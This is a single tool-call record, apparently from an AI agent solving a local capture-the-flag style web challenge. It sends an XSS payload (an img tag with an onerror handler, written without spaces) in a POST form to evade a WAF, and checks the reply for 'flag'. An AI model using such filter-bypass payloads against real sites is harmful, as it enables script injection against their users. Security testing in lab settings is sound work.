# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 测试POST表单提交及无空格事件处理器绕过WAF","directly_call_identifier":"xss_bypass_post_and_events","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32811","body":"name=\u003cimg/src=x/onerror=alert('XSS')\u003e","concurrent":5,"content-type":"application/x-www-form-urlencoded","delay-seconds":0,"https":"auto","keyword":"flag","max-body-size":4096,"method":"POST","paths":"/page","redirect-times":3,"timeout":10},"next_movements":[{"id":"xss_bypass_keyword_filter","op":"doing"}]}
```

